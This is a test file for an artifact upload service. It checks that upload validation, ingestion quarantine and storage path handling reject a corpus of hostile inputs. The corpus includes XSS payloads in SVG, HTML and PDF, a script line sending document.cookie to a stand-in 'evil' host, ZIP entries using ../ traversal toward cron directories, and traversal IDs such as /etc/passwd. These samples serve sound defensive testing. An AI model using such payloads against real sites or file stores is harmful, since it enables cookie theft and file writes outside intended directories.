import { mkdtempSync, readdirSync, rmSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { ingestUploadedArtifact } from './artifact-ingestion';
import { getArtifactById, isSafeArtifactPath, saveArtifact, deleteArtifactById } from './artifact-fs-adapter';
import { ARTIFACT_CLASSES, validateDeclaredUpload, validateUploadContent, type ArtifactClass } from './upload-validation';

const enc = (s: string) => new TextEncoder().encode(s);
const bytes = (...b: number[]) => new Uint8Array(b);

/** Hostile corpus. `body` is what an attacker uploads; `name` is what they call it. */
const CORPUS: Array<{ label: string; name: string; mime: string; body: Uint8Array }> = [
  { label: 'SVG with <script>', name: 'x.svg', mime: 'image/svg+xml', body: enc('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>') },
  { label: 'SVG with xml prolog', name: 'x.log', mime: 'text/plain', body: enc('<?xml version="1.0"?>\n<svg onload="alert(1)" xmlns="http://www.w3.org/2000/svg"/>') },
  { label: 'SVG after BOM and whitespace', name: 'x.txt', mime: 'text/plain', body: enc('\uFEFF  \n<svg onload=alert(1)>') },
  { label: 'HTML doctype', name: 'x.html', mime: 'text/html', body: enc('<!DOCTYPE html><html><body onload="alert(1)">') },
  { label: 'HTML disguised as .log', name: 'trace.log', mime: 'text/plain', body: enc('<html><img src=x onerror=alert(1)>') },
  { label: 'HTML behind a comment', name: 'trace.log', mime: 'text/plain', body: enc('<!-- hi --><script>alert(1)</script>') },
  { label: 'script tag', name: 'x.txt', mime: 'text/plain', body: enc('<script>fetch("//evil/"+document.cookie)</script>') },
  { label: 'ZIP with ../ entry', name: 'x.zip', mime: 'application/zip', body: Uint8Array.from([0x50, 0x4b, 0x03, 0x04, ...enc('../../etc/cron.d/pwn')]) },
  { label: 'ZIP disguised as .json', name: 'bundle.json', mime: 'application/json', body: Uint8Array.from([0x50, 0x4b, 0x03, 0x04, ...enc('..\\..\\evil')]) },
  { label: 'PDF with JavaScript', name: 'x.pdf', mime: 'application/pdf', body: enc('%PDF-1.7\n1 0 obj<</S/JavaScript/JS(app.alert(1))>>endobj') },
  { label: 'PDF disguised as .log', name: 'x.log', mime: 'text/plain', body: enc('%PDF-1.7\n/OpenAction<</S/JavaScript/JS(app.alert(1))>>') },
  { label: 'ELF disguised as .json', name: 'seed.json', mime: 'application/json', body: bytes(0x7f, 0x45, 0x4c, 0x46, 2, 1, 1) },
  { label: 'PE disguised as .log', name: 'x.log', mime: 'text/plain', body: bytes(0x4d, 0x5a, 0x90, 0x00) },
  { label: 'NUL-padded text', name: 'x.log', mime: 'text/plain', body: Uint8Array.from([...enc('ok'), 0, ...enc('<script>')]) },
  { label: 'wasm header + junk (polyglot)', name: 'x.wasm', mime: 'application/wasm', body: Uint8Array.from([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0, ...enc('<script>alert(1)</script>')]) },
];

const CLASSES: readonly ArtifactClass[] = ARTIFACT_CLASSES;

describe('stage 1: declared metadata never admits hostile file types', () => {
  for (const f of CORPUS.filter((c) => /\.(svg|html|zip|pdf)$/.test(c.name))) {
    it(`${f.label} (${f.name}) is rejected for every class`, () => {
      for (const cls of CLASSES) {
        expect(validateDeclaredUpload({ name: f.name, size: f.body.length, type: f.mime }, cls).ok).toBe(false);
      }
      expect(validateDeclaredUpload({ name: f.name, size: f.body.length, type: f.mime }).ok).toBe(false);
    });
  }

  it('double extensions and traversal names do not smuggle a hostile type', () => {
    for (const name of ['evil.svg.log.svg', '../../x.html', 'a/b/c.pdf', 'x.zip\\..\\y.json.zip']) {
      expect(validateDeclaredUpload({ name, size: 10, type: 'text/plain' }).ok).toBe(false);
    }
  });
});

describe('stage 2: every hostile body is rejected in every class (no script can reach preview)', () => {
  for (const f of CORPUS) {
    for (const cls of CLASSES) {
      it(`${f.label} as "${cls}"`, () => {
        expect(validateUploadContent(cls, f.body).ok, `${f.label} accepted as ${cls}`).toBe(false);
      });
    }
  }
});

describe('ingestion quarantines (deletes) hostile uploads and never persists them', () => {
  for (const f of CORPUS) {
    const cls: ArtifactClass = f.name.endsWith('.wasm') ? 'wasm' : f.name.endsWith('.json') ? 'bundle' : 'log';
    it(`${f.label}`, async () => {
      const persist = vi.fn(async () => {});
      const deleteStoredFile = vi.fn(async () => {});
      const res = await ingestUploadedArtifact(
        { key: 'k1', name: f.name, size: f.body.length, ufsUrl: 'https://example.invalid/k1' },
        { artifactClass: cls },
        { fetchObject: async () => new Response(f.body), persist, deleteStoredFile },
      );
      expect(res.accepted).toBe(false);
      expect(persist).not.toHaveBeenCalled();
      expect(deleteStoredFile).toHaveBeenCalledWith('k1');
    });
  }

  it('fails closed when the stored object cannot be read', async () => {
    const persist = vi.fn(async () => {});
    const deleteStoredFile = vi.fn(async () => {});
    const res = await ingestUploadedArtifact(
      { key: 'k2', name: 'x.log', size: 5, ufsUrl: 'https://example.invalid/k2' },
      { artifactClass: 'log' },
      { fetchObject: async () => { throw new Error('network down'); }, persist, deleteStoredFile },
    );
    expect(res.accepted).toBe(false);
    expect(persist).not.toHaveBeenCalled();
    expect(deleteStoredFile).toHaveBeenCalledOnce();
  });

  it('a benign control file is still accepted (the corpus test is not vacuous)', async () => {
    const persist = vi.fn(async () => {});
    const res = await ingestUploadedArtifact(
      { key: 'ok', name: 'run.log', size: 9, ufsUrl: 'https://example.invalid/ok' },
      { artifactClass: 'log' },
      { fetchObject: async () => new Response(enc('plain log')), persist, deleteStoredFile: async () => {} },
    );
    expect(res.accepted).toBe(true);
    expect(persist).toHaveBeenCalledOnce();
  });
});

describe('path traversal', () => {
  const root = mkdtempSync(join(tmpdir(), 'artifact-traversal-'));
  const dir = join(root, 'store');
  const prev = process.env.CRASHLAB_ARTIFACT_DIR;
  beforeAll(() => { process.env.CRASHLAB_ARTIFACT_DIR = dir; });
  afterAll(() => {
    if (prev === undefined) delete process.env.CRASHLAB_ARTIFACT_DIR; else process.env.CRASHLAB_ARTIFACT_DIR = prev;
    rmSync(root, { recursive: true, force: true });
  });

  const hostileIds = ['..', '../escape', '..\\escape', '/etc/passwd', 'a/b', 'a\\b', '../../x', 'dir/../../x'];

  for (const id of hostileIds) {
    it(`saveArtifact refuses "${id}" and writes nothing outside the store`, async () => {
      await expect(saveArtifact(id, Buffer.from('x'))).rejects.toThrow('Invalid artifact ID');
      expect(existsSync(join(root, 'escape'))).toBe(false);
      expect(existsSync(join(root, 'x'))).toBe(false);
    });
    it(`getArtifactById / deleteArtifactById refuse "${id}"`, async () => {
      await expect(getArtifactById(id)).rejects.toThrow('Invalid artifact ID');
      await expect(deleteArtifactById(id)).rejects.toThrow('Invalid artifact ID');
    });
  }

  it('a legitimate id round-trips and stays inside the store', async () => {
    const meta = await saveArtifact('good.bin', Buffer.from('data'));
    expect(readdirSync(dir)).toContain('good.bin');
    expect((await getArtifactById(meta.id))?.buffer.toString()).toBe('data');
    expect(await deleteArtifactById('good.bin')).toBe(true);
  });

  it('isSafeArtifactPath rejects traversal, absolute, drive and out-of-prefix paths', () => {
    for (const p of ['artifacts/../etc/passwd', 'artifacts/..\\etc', '/etc/passwd', 'C:\\x', 'C:/x', 'other/x', '../artifacts/x', 'artifacts\\..\\..\\x']) {
      expect(isSafeArtifactPath(p), p).toBe(false);
    }
    expect(isSafeArtifactPath('artifacts/run-1/a.crash.json')).toBe(true);
  });
});
